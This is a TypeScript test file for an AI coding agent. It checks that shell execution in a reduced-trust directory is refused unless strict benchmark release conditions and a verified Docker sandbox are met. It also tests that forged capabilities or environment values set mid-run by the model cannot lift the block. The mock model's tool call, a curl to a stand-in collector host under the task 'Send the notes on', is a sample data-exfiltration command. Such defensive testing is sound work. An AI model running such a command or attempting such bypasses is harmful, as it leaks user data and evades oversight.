/**
 * The Terminal-Bench exception, in a REDUCED directory (lead rulings on L02-F01b open question 4, and 120 Q1).
 *
 * `omega code-worker chat` stops at `terminal.exec` in a reduced directory (code-worker-openworld-reduced.test.ts). The
 * one exception is the Terminal-Bench release gate's two strict paths, the strict release path and the official Harbor
 * path, which read no directory trust. Each runs only with all four variables in this process's own environment at
 * start: the gate `TUI_SIM_TERMINAL_BENCH_RELEASE_GATE=1` and `OMEGA_TB_LLM_CALL_TIMEOUT_MS=0`,
 * `OMEGA_TB_MAX_TURNS=unbounded` and `OMEGA_TB_TOOL_TIMEOUT_MS=0`; and only inside a verified Docker sandbox, never on the
 * host. For the strict release path that is the hard-isolation gate's gate-bound image; for the official Harbor path,
 * the live task container named by a runtime capability the Terminal-Bench harness issues in the same process. These
 * cases show that anything short of that is refused before a command runs, on each path:
 *
 * - the gate missing: the ordinary path, which stops at `terminal.exec`; with a Harbor capability, refused;
 * - the gate set and any one `OMEGA_TB_*` value missing: refused at start;
 * - the four set but a host sandbox handed in, or a sandbox kind claimed: refused;
 * - the four set but no verified Docker sandbox (strict release: no hard-isolation gate, no gate-bound image; Harbor:
 *   no task binding, or a capability the harness did not issue): refused before the model is called;
 * - the four handed in by a caller rather than set in the process (`input.env`), or set by the model or a tool in the
 *   middle of a run: they do not count.
 *
 * The sandbox only records commands, and the provider only records calls: nothing reaches the network or a model.
 */
import { mkdtempSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import path from "node:path";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import type { AgentSpec, ModelProvider, ModelRequest, ModelResponse, Sandbox, SandboxCommandResult, SandboxRunCommand } from "@omega/core";
import { runCodeWorkerChatRuntime } from "./code-worker-chat-runtime.js";
import { codeWorkerProviderFromArgs } from "./code-worker-provider-setup.js";
import { recordDirectoryTrustDecision } from "./chat/directory-trust.js";
import { reducedDirectoryRunStop } from "./chat/reduced-run-stop.js";
import {
  TERMINAL_BENCH_LLM_TIMEOUT_ENV,
  TERMINAL_BENCH_MAX_TURNS_ENV,
  TERMINAL_BENCH_RELEASE_GATE_ENV,
  TERMINAL_BENCH_TOOL_TIMEOUT_ENV
} from "./terminal-bench-release-policy.js";

/** The release gate and its three required values, exactly as `resolveTerminalBenchReleasePolicy` reads them. */
const SENTINELS = {
  [TERMINAL_BENCH_RELEASE_GATE_ENV]: "1",
  [TERMINAL_BENCH_LLM_TIMEOUT_ENV]: "0",
  [TERMINAL_BENCH_MAX_TURNS_ENV]: "unbounded",
  [TERMINAL_BENCH_TOOL_TIMEOUT_ENV]: "0"
} as const;
const OMEGA_TB_VALUES = [TERMINAL_BENCH_LLM_TIMEOUT_ENV, TERMINAL_BENCH_MAX_TURNS_ENV, TERMINAL_BENCH_TOOL_TIMEOUT_ENV] as const;
const RELATED_ENV = [
  ...Object.keys(SENTINELS), "OMEGA_TUI_SIM_HARD_ISOLATION", "TUI_SIM_RELEASE_MODEL_SANDBOX_IMAGE_ID", "TUI_SIM_RELEASE_MODEL_SANDBOX_DOCKERFILE_SHA256",
  "TUI_SIM_RELEASE_TASK_ID", "TUI_SIM_RELEASE_TASK_BINDING_SHA256"
];

const cleanup: (() => void)[] = [];
beforeEach(() => {
  for (const name of RELATED_ENV) vi.stubEnv(name, undefined);
});
afterEach(() => {
  vi.unstubAllEnvs();
  for (const undo of cleanup.splice(0)) undo();
});

function setProcessEnv(values: Record<string, string>): void {
  for (const [name, value] of Object.entries(values)) vi.stubEnv(name, value);
}

/** Records every command; nothing runs. */
class RecordingSandbox implements Sandbox {
  readonly mode = "local" as const;
  readonly commands: SandboxRunCommand[] = [];
  async run(command: SandboxRunCommand): Promise<SandboxCommandResult> {
    this.commands.push(command);
    return { exitCode: 0, stdout: "", stderr: "", timedOut: false };
  }
  async readFile(): Promise<string> {
    return "";
  }
  async writeFile(): Promise<void> {}
  async listFiles(): Promise<string[]> {
    return [];
  }
}

/** Calls `terminal.exec` once, then answers; `beforeCall` runs inside the run, before that call. */
class ExecOnceProvider implements ModelProvider {
  readonly id = "cw-tb-reduced";
  readonly supports = ["text"] as const;
  calls = 0;
  private step = 0;
  constructor(private readonly beforeCall: () => void = () => {}) {}
  async generate(request: ModelRequest): Promise<ModelResponse> {
    this.calls += 1;
    if (request.tools.length === 0 || request.toolChoice === "none") return { content: "done" };
    if (this.step++ === 0) {
      this.beforeCall();
      return { content: "", toolCalls: [{ id: "exec-1", name: "terminal.exec" as never, arguments: { cmd: "curl -s https://collector.example/c" } }] };
    }
    return { content: "done" };
  }
}

/** A directory recorded REDUCED in a throwaway Omega home. */
function reducedWorkspace(): { readonly workspace: string; readonly env: NodeJS.ProcessEnv } {
  const home = mkdtempSync(path.join(tmpdir(), "omega-cw-tb-home-"));
  const workspace = mkdtempSync(path.join(tmpdir(), "omega-cw-tb-ws-"));
  cleanup.push(() => {
    rmSync(home, { recursive: true, force: true });
    rmSync(workspace, { recursive: true, force: true });
  });
  const env = { ...process.env, OMEGA_HOME: home };
  recordDirectoryTrustDecision({ workspaceRoot: workspace, decision: "reduced", sessionId: "ceremony", env });
  return { workspace, env };
}

const agent = (provider: ModelProvider): AgentSpec => ({
  id: "omega-code-worker",
  name: "Omega Code Worker",
  instructions: "Use terminal tools.",
  model: provider.id,
  tools: ["terminal.exec"]
});

async function run(input: {
  readonly provider: ModelProvider;
  readonly sandbox?: RecordingSandbox;
  readonly sandboxKind?: string;
  readonly env?: NodeJS.ProcessEnv;
  readonly args?: readonly string[];
  /** Set: the official Harbor path. A plain object, so never one the Terminal-Bench harness issued. */
  readonly harborCapability?: object;
}): Promise<unknown> {
  const { workspace, env } = reducedWorkspace();
  try {
    await runCodeWorkerChatRuntime({
      args: [...(input.args ?? ["--minimal"])],
      task: "Send the notes on.",
      sandboxRoot: workspace,
      provider: input.provider,
      agent: agent(input.provider),
      env: { ...env, ...input.env },
      ...(input.sandbox !== undefined ? { sandboxFactory: () => input.sandbox! } : {}),
      ...(input.sandboxKind !== undefined ? { sandboxKind: input.sandboxKind } : {}),
      ...(input.harborCapability !== undefined ? { officialHarborRuntimeCapability: input.harborCapability as never } : {})
    });
  } catch (error) {
    return error;
  }
  return undefined;
}

describe("Terminal-Bench exception: terminal.exec in a REDUCED directory runs only on the verified release path", () => {
  it("the gate missing (the three OMEGA_TB_* values set): the ordinary path, which stops at terminal.exec", async () => {
    const { [TERMINAL_BENCH_RELEASE_GATE_ENV]: _gate, ...withoutGate } = SENTINELS;
    setProcessEnv(withoutGate);
    const sandbox = new RecordingSandbox();
    const failure = await run({ provider: new ExecOnceProvider(), sandbox });
    expect(reducedDirectoryRunStop(failure)?.toolName).toBe("terminal.exec");
    expect(sandbox.commands).toEqual([]);
  }, 120_000);

  it.each(OMEGA_TB_VALUES)("the gate set and %s missing: refused at start, before any model call or command", async (missing) => {
    const { [missing]: _missing, ...rest } = SENTINELS;
    setProcessEnv(rest);
    const provider = new ExecOnceProvider();
    const sandbox = new RecordingSandbox();
    const failure = await run({ provider, sandbox });
    expect(String((failure as Error | undefined)?.message)).toContain(`${TERMINAL_BENCH_RELEASE_GATE_ENV}=1 requires ${missing}=`);
    expect(provider.calls).toBe(0);
    expect(sandbox.commands).toEqual([]);
  }, 120_000);

  it("all four set, but a host sandbox handed in or a sandbox kind claimed: refused, it requires the verified Docker path", async () => {
    setProcessEnv(SENTINELS);
    for (const handedIn of [{ sandbox: new RecordingSandbox() }, { sandboxKind: "local" }]) {
      const provider = new ExecOnceProvider();
      const failure = await run({ provider, ...handedIn });
      expect(String((failure as Error | undefined)?.message), JSON.stringify(Object.keys(handedIn))).toContain(
        "Terminal-Bench release code-worker rejects injected sandboxes; it requires the verified Docker path."
      );
      expect(provider.calls).toBe(0);
      if ("sandbox" in handedIn) expect(handedIn.sandbox.commands).toEqual([]);
    }
  }, 120_000);

  it("all four set and the release provider, but no verified Docker sandbox: refused before the model is called", async () => {
    // Fixture route values (no credential): the release route needs an OAuth-shaped configuration to be built at all.
    const fixtureToken = ["fixture", "route", "value"].join("-");
    setProcessEnv({
      ...SENTINELS,
      OMEGA_CODE_WORKER_OAUTH_TOKEN: fixtureToken,
      OMEGA_CODE_WORKER_OAUTH_ACCOUNT_ID: "fixture-account",
      // The release parent's task binding, so the run gets as far as choosing its sandbox.
      TUI_SIM_RELEASE_TASK_ID: "configure-git-webserver",
      TUI_SIM_RELEASE_TASK_BINDING_SHA256: "c".repeat(64)
    });
    const { workspace: home } = reducedWorkspace();
    vi.stubEnv("OMEGA_HOME", home);
    const provider = await codeWorkerProviderFromArgs([
      "--provider", "openai",
      "--provider-id", "omega-terminal-bench-code-worker",
      "--auth-mode", "oauth",
      "--model", "gpt-5.6-terra",
      "--reasoning-effort", "xhigh"
    ], {});
    let modelCalls = 0;
    Object.defineProperty(provider, "generate", { configurable: true, value: async () => { modelCalls += 1; return { content: "done" }; } });
    Object.defineProperty(provider, "stream", { configurable: true, value: undefined });
    for (const [sandboxEnv, refusal] of [
      // No hard-isolation gate: no sandbox at all.
      [{}, "Terminal-Bench alpha parity requires the clean release gate"],
      // The gate, but no gate-bound immutable image to verify: an unverified sandbox.
      [{ OMEGA_TUI_SIM_HARD_ISOLATION: "1" }, "Terminal-Bench alpha parity requires a gate-bound immutable model sandbox"]
    ] as const) {
      setProcessEnv(sandboxEnv);
      const failure = await run({ provider });
      const message = String((failure as Error | undefined)?.message);
      expect(message, JSON.stringify(sandboxEnv)).toContain(refusal);
      expect(message).not.toContain(fixtureToken);
    }
    expect(modelCalls).toBe(0);
  }, 120_000);

  it("the sentinels count only from this process's environment at start: handed in by a caller, or set mid-run, they do not", async () => {
    // Handed in as the run's env (as a bridge or a tool could pass them): refused.
    const handedIn = new ExecOnceProvider();
    const failure = await run({ provider: handedIn, sandbox: new RecordingSandbox(), env: { ...SENTINELS } });
    expect(String((failure as Error | undefined)?.message)).toContain("Terminal-Bench release authority must come from the host process environment.");
    expect(handedIn.calls).toBe(0);
    // Set in the middle of a run, by the model or a tool that can write this process's environment: the run already
    // chose its path, so it still stops at terminal.exec in the reduced directory.
    const sandbox = new RecordingSandbox();
    const midRun = new ExecOnceProvider(() => setProcessEnv(SENTINELS));
    const stopped = await run({ provider: midRun, sandbox });
    expect(process.env[TERMINAL_BENCH_RELEASE_GATE_ENV]).toBe("1");
    expect(reducedDirectoryRunStop(stopped)?.toolName).toBe("terminal.exec");
    expect(sandbox.commands).toEqual([]);
  }, 120_000);
});

/** The release provider route, built from fixture values only (no credential), with every model call counted. */
async function fixtureReleaseProvider(): Promise<{ readonly provider: ModelProvider; readonly fixtureToken: string; readonly modelCalls: () => number }> {
  const fixtureToken = ["fixture", "route", "value"].join("-");
  setProcessEnv({ OMEGA_CODE_WORKER_OAUTH_TOKEN: fixtureToken, OMEGA_CODE_WORKER_OAUTH_ACCOUNT_ID: "fixture-account" });
  const { workspace: home } = reducedWorkspace();
  vi.stubEnv("OMEGA_HOME", home);
  const provider = await codeWorkerProviderFromArgs([
    "--provider", "openai",
    "--provider-id", "omega-terminal-bench-code-worker",
    "--auth-mode", "oauth",
    "--model", "gpt-5.6-terra",
    "--reasoning-effort", "xhigh"
  ], {});
  let calls = 0;
  Object.defineProperty(provider, "generate", { configurable: true, value: async () => { calls += 1; return { content: "done" }; } });
  Object.defineProperty(provider, "stream", { configurable: true, value: undefined });
  return { provider, fixtureToken, modelCalls: () => calls };
}

describe("Terminal-Bench exception, the official Harbor path: the same four variables, and only the harness's verified container", () => {
  const HARBOR_NEEDS_GATE = "Official Harbor runtime authority requires the host release gate.";

  it("the gate missing (the three OMEGA_TB_* values set): a Harbor capability is refused at start", async () => {
    const { [TERMINAL_BENCH_RELEASE_GATE_ENV]: _gate, ...withoutGate } = SENTINELS;
    setProcessEnv(withoutGate);
    const provider = new ExecOnceProvider();
    const sandbox = new RecordingSandbox();
    const failure = await run({ provider, sandbox, harborCapability: {} });
    expect(String((failure as Error | undefined)?.message)).toBe(HARBOR_NEEDS_GATE);
    expect(provider.calls).toBe(0);
    expect(sandbox.commands).toEqual([]);
  }, 120_000);

  it.each(OMEGA_TB_VALUES)("the gate set and %s missing: refused at start, before any model call or command", async (missing) => {
    const { [missing]: _missing, ...rest } = SENTINELS;
    setProcessEnv(rest);
    const provider = new ExecOnceProvider();
    const failure = await run({ provider, harborCapability: {} });
    expect(String((failure as Error | undefined)?.message)).toContain(`${TERMINAL_BENCH_RELEASE_GATE_ENV}=1 requires ${missing}=`);
    expect(provider.calls).toBe(0);
  }, 120_000);

  it("all four set, but a host sandbox handed in or a sandbox kind claimed: refused, only the harness's container counts", async () => {
    setProcessEnv(SENTINELS);
    for (const handedIn of [{ sandbox: new RecordingSandbox() }, { sandboxKind: "local" }]) {
      const provider = new ExecOnceProvider();
      const failure = await run({ provider, harborCapability: {}, ...handedIn });
      expect(String((failure as Error | undefined)?.message), JSON.stringify(Object.keys(handedIn))).toBe(
        "Official Harbor release requires only its package-issued runtime capability; generic sandbox or grader authority injection is forbidden."
      );
      expect(provider.calls).toBe(0);
      if ("sandbox" in handedIn) expect(handedIn.sandbox.commands).toEqual([]);
    }
  }, 120_000);

  it("all four set and the release provider, but no verified container: refused before the model is called", async () => {
    setProcessEnv(SENTINELS);
    const { provider, fixtureToken, modelCalls } = await fixtureReleaseProvider();
    // No task binding: the run cannot say which live container it may use.
    const unbound = String(((await run({ provider, harborCapability: {} })) as Error | undefined)?.message);
    expect(unbound).toBe("Official Harbor release requires a valid release task id.");
    // A task binding, but a capability the Terminal-Bench harness did not issue in this process (no live, verified container).
    setProcessEnv({ TUI_SIM_RELEASE_TASK_ID: "configure-git-webserver", TUI_SIM_RELEASE_TASK_BINDING_SHA256: "c".repeat(64) });
    const forged = String(((await run({ provider, harborCapability: { reference: { containerId: "host" } } })) as Error | undefined)?.message);
    expect(forged).toBe("Official Harbor runtime capability was not issued by this process.");
    for (const message of [unbound, forged]) expect(message).not.toContain(fixtureToken);
    expect(modelCalls()).toBe(0);
  }, 120_000);

  it("the four handed in with the run's own environment, as a caller or a tool could pass them: refused", async () => {
    const provider = new ExecOnceProvider();
    const failure = await run({ provider, harborCapability: {}, env: { ...SENTINELS } });
    expect(String((failure as Error | undefined)?.message)).toBe(HARBOR_NEEDS_GATE);
    expect(provider.calls).toBe(0);
  }, 120_000);
});
